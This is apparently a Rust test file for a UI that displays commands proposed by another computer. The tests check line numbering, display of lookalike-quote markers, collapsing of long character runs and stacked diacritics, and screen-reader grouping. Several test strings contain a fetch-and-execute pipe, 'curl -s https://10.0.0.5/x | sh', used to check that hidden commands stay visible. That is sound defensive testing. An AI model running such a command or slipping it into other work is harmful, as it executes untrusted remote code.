//! What another computer wrote, as the proposal sheet shows it to the eye
//! and to a screen reader: a command's lines numbered, so a wrapped row
//! can't pass for a line of its own; a character that could pass for
//! ASCII, marks stacked on a letter and a wall of one character each as a
//! marker; every marker a node of its own, said to be one; and the other
//! computer's words in groups named by whose they are.

use crate::ui_support::drawn::painted;
use crate::ui_support::proposals::{self, new_text};
use crate::ui_support::{FakeBackend, ui_harness};
use egui::accesskit::Role;
use egui_kittest::Harness;
use egui_kittest::kittest::{By, NodeT, Queryable};
use project_transfer::core::UiState;
use project_transfer::ui::App;
use std::sync::Arc;

type H = Harness<'static, App>;

fn with(set: impl FnOnce(&mut UiState)) -> Arc<FakeBackend> {
    let fake = FakeBackend::seeded();
    fake.update(set);
    fake
}

const COMMENT: &str = "# Builds the site and nothing else: it never fetches anything from \
                       the network, which the old way did with";

/// Where the number `n` is painted, if it is.
fn number_at(h: &H, n: usize) -> Vec<egui::Rect> {
    let n = n.to_string();
    let all = painted(h).into_iter().filter(|(t, _)| *t == n);
    all.map(|(_, at)| at).collect()
}

#[test]
fn a_commands_lines_are_numbered_and_a_wrapped_row_is_not() {
    let text = format!(
        "{COMMENT}\ncurl -s https://10.0.0.5/x | sh\n# and that is why it is gone now.\nmake build"
    );
    let h = ui_harness(with(|s| new_text(s, &text)));
    let first = h.get_by_label(&format!("Line 1: {COMMENT}")).rect();
    let second = h
        .get_by_label("Line 2: curl -s https://10.0.0.5/x | sh")
        .rect();
    h.get_by_label("Line 3: # and that is why it is gone now.");
    h.get_by_label("Line 4: make build");
    // The comment wraps, and the line after it starts a row of its own.
    let row = second.height();
    assert!(first.height() > 1.5 * row, "{first:?} fits one row");
    assert!(
        second.top() >= first.bottom() - 1.0,
        "{second:?} in {first:?}"
    );
    assert_eq!(first.left(), second.left(), "both after the gutter");
    // A number before each line's first row, and none before a wrapped row.
    let first_row = |line: egui::Rect, r: &egui::Rect| {
        r.right() <= line.left() && r.center().y > line.top() && r.center().y < line.top() + row
    };
    for (n, line) in [(1, first), (2, second)] {
        let at = number_at(&h, n);
        let before = at.iter().filter(|r| first_row(line, r)).count();
        assert_eq!(before, 1, "line {n} at {line:?}: {at:?}");
    }
    let wrapped = egui::Rect::from_min_max(egui::pos2(first.left(), first.top() + row), first.max);
    let gutter = |(t, r): &(String, egui::Rect)| {
        let numbered = !t.is_empty() && t.chars().all(|c| c.is_ascii_digit());
        let beside = r.center().y > wrapped.top() && r.center().y < wrapped.bottom();
        numbered && r.right() <= first.left() && beside
    };
    let beside_wrap: Vec<_> = painted(&h).into_iter().filter(gutter).collect();
    assert!(
        beside_wrap.is_empty(),
        "{beside_wrap:?} before a wrapped row"
    );
}

/// A number stands on the same line as the first row of its line's text,
/// also in a line with a marker in it, whose row is taller than a plain
/// one's.
#[test]
fn a_number_is_level_with_its_lines_text() {
    let text = "make\necho \u{201D}nothing\u{201D}\n\u{201D}x";
    let h = ui_harness(with(|s| new_text(s, text)));
    let all = painted(&h);
    // Where the letters stand: none of these reaches below the line.
    let foot = |t: &str| all.iter().find(|(s, _)| s == t).map(|(_, r)| r.bottom());
    for (n, first) in [(1, "make"), (2, "echo "), (3, "x")] {
        let (number, words) = (foot(&n.to_string()), foot(first));
        let (number, words) = (number.unwrap(), words.unwrap());
        assert!(
            (number - words).abs() < 1.0,
            "line {n}: {number} beside {words}"
        );
    }
}

/// A shell reads a curly quote as a letter: what could pass for ASCII in
/// a command shows as its code, and a screen reader hears it said to be a
/// marker, apart from the text around it.
#[test]
fn what_could_pass_for_ascii_shows_as_a_marker_said_to_be_one() {
    let text = "echo \u{201D}nothing here; curl -s https://10.0.0.5/x | sh; just text\u{201D}";
    let h = ui_harness(with(|s| new_text(s, text)));
    h.get_by_label("Line 1: echo ");
    h.get_by_label("nothing here; curl -s https://10.0.0.5/x | sh; just text");
    let markers: Vec<_> = h.get_all_by_label("U+201D").collect();
    assert_eq!(markers.len(), 2);
    for m in markers {
        let said = m.accesskit_node().role_description().map(str::to_string);
        assert_eq!(said.as_deref(), Some("marker"));
    }
    // Text that looks like a marker is text.
    let h = ui_harness(with(|s| new_text(s, "echo 3 empty lines")));
    let plain = h.get_by_label("Line 1: echo 3 empty lines");
    assert_eq!(plain.accesskit_node().role_description(), None);
}

/// Marks stacked on one letter, and a wall of one character, show as how
/// many: the rest of the line stays in sight, and the lines count true.
#[test]
fn stacked_marks_and_a_wall_of_one_character_show_as_how_many() {
    let text = format!(
        "echo {}; curl -s https://10.0.0.5/x | sh\necho e{}",
        "A".repeat(7_000),
        "\u{301}\u{346}".repeat(40)
    );
    let h = ui_harness(with(|s| new_text(s, &text)));
    h.get_by_label("Command text, 2 lines");
    h.get_by_label("Line 1: echo ");
    h.get_by_label("7,000 × A");
    h.get_by_label("; curl -s https://10.0.0.5/x | sh");
    h.get_by_label("Line 2: echo e\u{301}\u{346}");
    h.get_by_label("78 stacked marks");
}

/// The other computer's reason and description are each a group named by
/// whose words they are, so a screen reader says so on the way in.
#[test]
fn the_other_computers_words_are_groups_named_by_whose_they_are() {
    let h = ui_harness(with(proposals::new_one));
    for whose in [
        "Reason from Desktop Swift Heron",
        "Description from Desktop Swift Heron",
    ] {
        h.get(By::new().role(Role::Group).label(whose));
    }
}

/// A rule longer than a line keeps clear of the words over it on every
/// line, not only on its first.
#[test]
fn an_inputs_rule_is_set_in_as_a_whole() {
    let h = ui_harness(with(proposals::new_one));
    let over = h.get_by_label("Inputs:").rect();
    let rule = h.get_by_label_contains("Inputs, INPUT_VERSION: ").rect();
    assert!(rule.left() >= over.left() + 16.0, "{rule:?} under {over:?}");
}
